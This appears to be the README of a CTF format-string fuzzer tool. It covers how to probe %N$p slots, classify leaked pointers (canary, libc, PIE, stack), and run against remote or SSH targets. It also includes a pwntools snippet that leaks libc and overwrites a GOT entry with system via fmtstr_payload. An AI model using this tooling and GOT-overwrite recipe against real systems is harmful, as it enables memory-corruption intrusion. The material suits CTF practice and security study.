# The Format-String Fuzzer (`pwntemplate.fuzzer`)

A standalone format-string fuzzer and memory-mapper. Point it at a vulnerable
binary and it probes `%1$p, %2$p, …`, then **classifies every leaked pointer** —
so instead of eyeballing a wall of hex you get a labelled map: which slot is your
own input, which is the canary, which is libc / PIE / stack / heap.

It powers the format-string fuzz step of the main tool, but it's fully usable on
its own.

```
$ python3 -m pwntemplate.fuzzer ./chall
[*] Starting Auto-Fuzzer on ./chall
[*] Fuzzing first 40 indices...

[+] Index %06$p : 0x4141414141414141  <-- INPUT OFFSET (User Data)
[+] Index %09$p : 0x1e5c8f3a2b90bd00  <-- STACK CANARY
[+] Index %11$p : 0x7ffca9d3e8f0      <-- STACK ADDRESS
[+] Index %21$p : 0x7f4e8c0a1b40      <-- LIBC / LIB
[*] Fuzzing complete!
```

---

## 1. Why the classification matters

Every pwn exploit that uses a format string needs two numbers first:

1. **The input offset** — the `%N$p` index where *your own bytes* land. That's
   the number you use for arbitrary read/write (`%N$s`, `%N$n`).
2. **A useful leak** — a libc/PIE/stack pointer to defeat ASLR/PIE, or the canary.

Doing this by hand means sending `%1$p.%2$p.%3$p...`, counting columns, and
guessing which value is which. The fuzzer sends a **unique probe per index**
(`AAAAAAAA.%N$p`), so it can spot when the leak echoes your `AAAAAAAA`
(`0x4141414141414141`) — that's your offset — and it range-checks every other
pointer to tag it.

| label | colour | meaning |
|-------|--------|---------|
| `INPUT OFFSET (User Data)` | green | the leak equals `0x4141...41` → **this index is your input** |
| `STACK CANARY` | yellow | high-entropy value ending in `00` |
| `STACK ADDRESS` | cyan | `0x7ff...` range |
| `LIBC / LIB` | magenta | `0x7f...` shared-library range |
| `PIE (CODE BASE)` | blue | `0x55.../0x56...` code range |
| `HEAP` | red | `0x56.../0x57...` heap range |
| `NULL` / `ASCII: '...'` | dim | null, or the bytes decoded as little-endian ASCII |

Ranges are applied for the selected architecture (amd64 or i386).

## 2. Two ways to run it

```bash
python3 -m pwntemplate.fuzzer <binary> [options]   # module form (installed pkg)
python3 pwntemplate/fuzzer.py  <binary> [options]   # direct file form
```

Both are identical. Use whichever is handy.

## 3. Options

| flag | meaning |
|------|---------|
| `binary` | path to the local ELF (optional if `--blind`) |
| `-n, --num N` | how many indices to probe (default **40**) |
| `--prompt TEXT` | wait for `TEXT` before sending each probe (menu/echo binaries) |
| `--sequence SEQ` | comma-separated interaction script; `FUZZ` marks the probe slot (see §5) |
| `--host IP` | remote target — over a raw socket, **or** SSH if `--user` is given |
| `--port P` | remote port (SSH default 22) |
| `--user U` / `--passwd P` | run the binary **on a remote box over SSH** |
| `--rpath PATH` | remote binary path if it differs from the local one (SSH mode) |
| `--blind` | fuzz with **no local binary** (needs `--host` + `--port`) |
| `--arch {amd64,i386}` | architecture for `--blind` mode (default `amd64`) |

## 4. Common recipes

**Simplest — a binary that reads straight from stdin:**
```bash
python3 -m pwntemplate.fuzzer ./chall
```

**Probe more slots (deep stacks / find libc further down):**
```bash
python3 -m pwntemplate.fuzzer ./chall -n 80
```

**The binary prints a prompt first** (e.g. `Enter your name:`) — anchor on it so
the probe lands at the right moment:
```bash
python3 -m pwntemplate.fuzzer ./chall --prompt "name:"
```

**Remote socket target** (e.g. a `nc` service), no local binary:
```bash
python3 -m pwntemplate.fuzzer --blind --host 1.2.3.4 --port 1337
# add --arch i386 for 32-bit
```

**Remote binary over SSH** (run it on the challenge box itself):
```bash
python3 -m pwntemplate.fuzzer ./local_copy \
    --host box.ctf --user ctf --passwd hunter2 \
    --rpath /home/ctf/chall
```

## 5. Menu-driven binaries — `--sequence`

Many challenges don't take your input immediately; you must navigate a menu
first. `--sequence` describes the whole interaction as a comma-separated list:

- `FUZZ` — the slot where the format-string probe is injected.
- **anything else** — a literal input sent verbatim to keep the program moving.

```
Example program:
    1) set name
    2) print name
    > _

The vuln is in option 2 (it printf's your name). To reach it:
```
```bash
# send "1", then our probe (the name), then "2" to trigger the printf
python3 -m pwntemplate.fuzzer ./chall --sequence '1,FUZZ,2'
```

Every non-`FUZZ` entry is sent exactly as typed, one line at a time. Combine with
`--prompt` if the menu prints a stable anchor before each read:

```bash
python3 -m pwntemplate.fuzzer ./chall --sequence '1,FUZZ,2' --prompt '>'
```

## 6. Reading the output → building the exploit

Say the fuzzer prints:

```
[+] Index %06$p : 0x4141414141414141  <-- INPUT OFFSET (User Data)
[+] Index %21$p : 0x7f4e8c0a1b40      <-- LIBC / LIB
```

- **Offset 6** is your input → use `6` as the pwntools `fmtstr_payload` offset.
- **Index 21** leaks a libc address → subtract the known symbol offset for a base.

```python
from pwn import *
elf = context.binary = ELF('./chall')

io = process()
io.sendline(b'%21$p')                    # grab the libc leak
libc_leak = int(io.recvline().strip(), 16)
libc.address = libc_leak - <offset_of_that_symbol>

# arbitrary write with the offset the fuzzer found:
payload = fmtstr_payload(6, {elf.got['exit']: libc.sym['system']})
io.sendline(payload)
```

## 7. How the main tool uses it

When `pwntemplate ./chall` detects a format-string vulnerability it runs this
fuzzer inline (single-shot) and prints the recovered input offset in the report.
Pass-through flags let you drive menu binaries without calling the fuzzer
directly:

```bash
pwntemplate ./chall --fuzz-num 60 --fuzz-sequence '1,FUZZ,2' --fuzz-prompt '>'
pwntemplate ./chall --no-fuzz            # skip it entirely
```

See [MANUAL.md §9](MANUAL.md#9-format-string-fuzzing) for the integration details.

## 8. Notes & limits

- The probe is `AAAAAAAA.%N$p`; the fuzzer looks for `AAAAAAAA.0x...` first, then
  falls back to any `0x...` on the line. If a binary mangles the echo, the leak
  may show as "No pointer leaked" — try `--prompt` so the read is aligned.
- Classification is **heuristic** (address ranges). A value tagged `Unknown` with
  an ASCII decode is often a string fragment on the stack — still useful.
- One fresh process is spawned per index (clean state each probe). For very large
  `-n` on slow remotes this takes a bit; keep `-n` sane over the network.
- `--blind` can't read ranges from a binary, so pick `--arch` correctly.
